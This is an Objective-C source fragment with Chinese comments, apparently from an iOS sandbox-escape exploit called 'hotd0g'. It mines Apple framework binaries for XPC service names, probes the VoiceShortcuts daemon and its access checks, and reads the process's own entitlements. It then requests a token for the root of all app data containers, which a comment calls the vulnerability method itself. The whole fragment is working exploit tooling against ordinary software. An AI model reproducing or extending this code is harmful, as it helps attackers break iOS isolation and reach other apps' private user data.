    for (NSDictionary *d in hits) {
        NSString *mach = [(NSArray *)d[@"mach"] componentsJoinedByString:@" | "];
        [out addObject:[NSString stringWithFormat:@"  · %@ label=%@ mach=%@",
                        d[@"file"], d[@"label"], mach.length ? mach : @"(无)"]];
    }

    // ③ 每个候选名：launchd 认不认
    NSArray<NSString *> *cands = CandidateServices();
    [out addObject:[NSString stringWithFormat:@"候选服务名：%lu 个", (unsigned long)cands.count]];
    for (NSString *name in cands) {
        [out addObject:[NSString stringWithFormat:@"  · %@ → %@", name, hd_bootstrap_check(name)]];
    }

    // ③b build258：从已加载镜像里挖出来的名字（不依赖沙盒能不能读系统 plist）
    [out addObject:@"— 镜像字符串挖出来的名字 —"];
    for (NSString *line in [hd_names_report() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ③c build266：daemon 真实协议在 iOS 27 上的方法签名。
    //     上游注释点明「reply 参数个数对不上就会得到误导性的 4097」，
    //     如果 Apple 在 27 上把 resolveBookmarkData 的回复从 3 个参数改成 2 个，
    //     表现就正好是「消息发出去、永远不回」——与我们看到的一模一样。
    [out addObject:@"— daemon 协议真实签名（VCVoiceShortcutManagerXPCInterface）—"];
    for (NSString *line in [HDProtocolDump() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ④ 静置连接（不调任何探针）—— 这一条才是"连不连得上"
    hd_reset_connection();
    NSDictionary *c = hd_connect();
    NSString *detail = c[@"error"] ?: c[@"control"] ?: @"(无)";
    [out addObject:[NSString stringWithFormat:@"连接（静置型）：ok=%@ alive=%@ state=%@ service=%@ · %@",
                    c[@"ok"] ?: @"?", c[@"alive"] ?: @"?", c[@"state"] ?: @"?",
                    c[@"service"] ?: @"?", detail]];
    BOOL connected = [c[@"ok"] boolValue] || [c[@"alive"] boolValue];

    // ⑤ 直取容器根目录 —— 不经过任何探针，这是漏洞方法本身
    if (connected) {
        NSDictionary *g = hd_grant(@"/private/var/mobile/Containers/Data");
        [out addObject:[NSString stringWithFormat:@"直取容器根：ok=%@ stage=%@ token=%@ %@B · %@",
                        g[@"ok"] ?: @"?", g[@"stage"] ?: @"?",
                        g[@"tokenClass"] ?: @"?", g[@"tokenBytes"] ?: @"0",
                        g[@"error"] ?: @"success"]];
    } else {
        [out addObject:@"直取容器根：连接没通，跳过（结论看上面那一行的 state）"];
    }

    // ★ build273：⑥ 原来这里跑「隔离探针 getVoiceShortcuts」，已删除。
    //   上游没有这个东西，而它正是「调用后连接被掐 4097」的直接制造者：
    //   在唯一那条连接之外再开一条连接去调需要权限校验的方法，被拒时
    //   daemon 会 cancel 整条连接。判活只靠 hd_connect 里的 resolveBookmarkData。

    // ⑦ build262：本进程到底带了哪些授权（csops 自读，不经任何推测）
    [out addObject:@"— 本进程 entitlements（csops 自读）—"];
    [out addObject:[NSString stringWithFormat:@"  %@", HDSelfEntitlements()]];

    // ⑧ daemon 那侧的判据：同一个 VCAccessSpecifier，在本进程里问它自己
    [out addObject:@"— daemon 判据镜像（VCAccessSpecifier）—"];
    for (NSString *line in [HDVCAccessMirror() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ⑨ 框架里出现过的授权名 —— daemon 在等的那个 key 一定在里面
    [out addObject:@"— 框架内授权名候选 —"];
    NSArray<NSString *> *ents = HDEntitlementCandidates();
    [out addObject:[NSString stringWithFormat:@"  共 %lu 个：%@",
                    (unsigned long)ents.count,
                    ents.count ? [ents componentsJoinedByString:@" , "] : @"(没捞到)"]];

    // ⑩ build265：磁盘上那份签名到底带了什么 —— 这是 daemon 认不认我们的唯一凭据
    [out addObject:@"— 本进程签名（直接读自己的 Mach-O）—"];
    for (NSString *line in [HDBinaryEntitlements() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ⑪ build265：SecTask 视角的身份（daemon 判「你是谁」就走这条）
    [out addObject:@"— 本进程签名身份（SecTask）—"];
    for (NSString *line in [HDSelfIdentity() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ⑫ build265：判据函数本体 —— 它引用的字符串就是它在等的东西
    [out addObject:@"— daemon 判据函数（VCAccessSpecifier 反汇编取证）—"];
    for (NSString *line in [HDDecisionSites() componentsSeparatedByString:@"\n"]) {
        [out addObject:line];
    }

    // ⑬ build266：载体 bookmark 的真身。
    //     「没有 fp: 记录」这句话有歧义 —— 是本来就没有，还是 TOC 走不通？
    //     把整张 TOC 打出来，一眼就能分辨。
    [out addObject:@"— 载体 bookmark 真身（TOC 全表）—"];
    {
        NSString *bmErr2 = nil;
        NSData *probeBM = BookmarkFor(NSHomeDirectory(), &bmErr2);
        if (probeBM.length) {
            for (NSString *line in [HDBMKeysOf(probeBM) componentsSeparatedByString:@"\n"]) {
                [out addObject:line];
            }
        } else {
            [out addObject:[NSString stringWithFormat:@"BookmarkFor(容器) 失败：%@",
                            bmErr2 ?: @"?"]];
        }
    }

    BOOL ok = connected;
    [out addObject:ok ? @"结论：CONNECT_OK（连接可用，看 ⑤ 的 token 决定 hotd0g 能不能真穿过去）"
                      : @"结论：CONNECT_FAIL（hotd0g 在本机连接层就被挡，代码层无解）"];
    hd_set_resolve_timeout(savedTimeout);
    return [out componentsJoinedByString:@"\n"];
}

#pragma mark - build258 · 从已加载镜像里挖真实服务名

/// 沙盒里读不到 `/System/Library/LaunchDaemons` 时，「按系统真名去找」就是空谈。
/// 但 dlopen 过的框架（VoiceShortcuts / SiriActions / WorkflowKit）**已经映射进本进程**，
/// 里面的字符串我们随便扫 —— 包括它自己登记或查找的 mach 服务名。
/// 这样即使 iOS 27 改了名，也能从二进制里把新名字捞出来，再拿 launchd 逐个验证。
static void HarvestStringsFromRange(const char *start, size_t size, NSMutableSet<NSString *> *set) {
    if (!start || size < 16) return;
    const char *p = start;
    const char *end = start + size;
    while (p < end) {
        while (p < end && (*p < 32 || *p > 126)) p++;
        const char *run = p;
        while (p < end && *p >= 32 && *p <= 126) p++;
        size_t len = (size_t)(p - run);
        if (len < 10 || len > 160 || run[0] != 'c') continue;
        char buf[161];
        memcpy(buf, run, len);
        buf[len] = 0;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (!s || ![s hasPrefix:@"com.apple."]) continue;
        if (!([s containsString:@"xpc"] || [s containsString:@"XPC"]
              || [s containsString:@"siri"] || [s containsString:@"Siri"]
              || [s containsString:@"hortcut"])) continue;
        [set addObject:s];
    }
}

static NSArray<NSString *> *ImageServiceNames(void) {
    NSMutableSet<NSString *> *set = [NSMutableSet set];
    uint32_t n = _dyld_image_count();
    for (uint32_t i = 0; i < n; i++) {
        const char *name = _dyld_get_image_name(i);
        if (!name) continue;
        if (!strstr(name, "VoiceShortcuts") && !strstr(name, "SiriActions")
            && !strstr(name, "WorkflowKit") && !strstr(name, "LinkServices")
            && !strstr(name, "SiriUI")) continue;
        const struct mach_header_64 *hdr =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!hdr) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *lc = (const struct load_command *)(hdr + 1);
        for (uint32_t c = 0; c < hdr->ncmds; c++) {
            if (lc->cmd == LC_SEGMENT_64) {
                const struct segment_command_64 *seg = (const struct segment_command_64 *)lc;
                // 只扫文件-backed 的那一段，避免踩到未映射的 zero-fill 页
                if (strcmp(seg->segname, "__TEXT") == 0
                    || strcmp(seg->segname, "__DATA_CONST") == 0) {
                    size_t sz = (size_t)seg->filesize;
                    if (sz > 0) {
                        HarvestStringsFromRange((const char *)(seg->vmaddr + slide), sz, set);
                    }
                }
            }
            lc = (const struct load_command *)((const char *)lc + lc->cmdsize);
        }
    }
    return [set.allObjects sortedArrayUsingSelector:@selector(compare:)];
}

/// 只留下 launchd 真认得（kr=0）的名字 —— 这些才是能连的。
static NSArray<NSString *> *ReachableImageNames(void) {
    NSMutableArray<NSString *> *ok = [NSMutableArray array];
    for (NSString *name in ImageServiceNames()) {
        mach_port_t port = MACH_PORT_NULL;
        kern_return_t kr = HDBootstrapLookup(name, &port);
        if (port != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), port);
        if ((int)kr == 0 && ![ok containsObject:name]) [ok addObject:name];
    }
    return ok;
}

NSString *hd_names_report(void) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSArray<NSString *> *mined = ImageServiceNames();
    [out addObject:[NSString stringWithFormat:@"镜像里挖到 %lu 个候选名", (unsigned long)mined.count]];
    for (NSString *name in mined) {
        NSString *kr = hd_bootstrap_check(name);
        BOOL live = [kr containsString:@"认得"];
        [out addObject:[NSString stringWithFormat:@"  %@ %@ → %@", live ? @"✅" : @"  ", name, kr]];
    }
    NSArray<NSString *> *reach = ReachableImageNames();
    [out addObject:[NSString stringWithFormat:@"launchd 认可 %lu 个：%@",
                    (unsigned long)reach.count,
                    reach.count ? [reach componentsJoinedByString:@" , "] : @"(无)"]];
    return [out componentsJoinedByString:@"\n"];
}
